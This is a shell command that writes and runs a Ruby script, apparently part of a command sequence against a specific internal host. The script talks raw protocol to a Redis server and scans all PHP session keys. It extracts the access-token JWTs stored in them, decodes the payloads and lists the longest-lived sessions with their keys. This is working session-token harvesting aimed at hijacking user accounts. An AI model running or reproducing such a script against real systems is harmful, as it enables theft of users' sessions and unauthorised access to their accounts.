cat > /tmp/r6.rb <<'RB'
require "socket"
require "timeout"
require "base64"
require "json"
H="10.235.174.131"; P=6379
def rr(s)
  line = s.gets; return nil if line.nil?
  t = line[0]; v = line[1..].strip
  case t
  when "+" then v
  when "-" then "ERR:#{v}"
  when ":" then v.to_i
  when "$"
    n = v.to_i; return nil if n < 0
    s.read(n + 2)[0, n]
  when "*"
    n = v.to_i; a = []; n.times { a << rr(s) }; a
  else line.strip
  end
end
def cmd(s, *a)
  s.write("*#{a.size}\r\n" + a.map { |x| "$#{x.to_s.bytesize}\r\n#{x}\r\n" }.join)
  rr(s)
end
Timeout.timeout(120) do
  s = TCPSocket.new(H, P)
  cur = "0"; n = 0; hits = []
  loop do
    r = cmd(s, "SCAN", cur, "MATCH", "PHPREDIS_SESSION:*", "COUNT", "1000")
    cur = r[0]
    (r[1] || []).each do |k|
      n += 1
      ttl = cmd(s, "TTL", k)
      next unless ttl.is_a?(Integer) && ttl > 590000
      v = cmd(s, "GET", k)
      next unless v && (m = v.match(/"access_token";s:\d+:"(eyJ[^"]+)"/))
      parts = m[1].split(".")
      pl = JSON.parse(Base64.urlsafe_decode64(parts[1] + "=" * ((4 - parts[1].length % 4) % 4)))
      hits << [pl["exp"].to_i, pl["iat"].to_i, pl["aud"], pl["jti"], k, ttl]
    end
    break if cur == "0"
  end
  hits.sort_by! { |x| -x[0] }
  puts "scanned=#{n} hits=#{hits.size} now=#{Time.now.to_i}"
  hits.first(10).each { |e| puts "exp=#{e[0]} iat=#{e[1]} aud=#{e[2]} jti=#{e[3]} key=#{e[4]} ttl=#{e[5]}" }
  s.close
end
RB
timeout 130 ruby /tmp/r6.rb
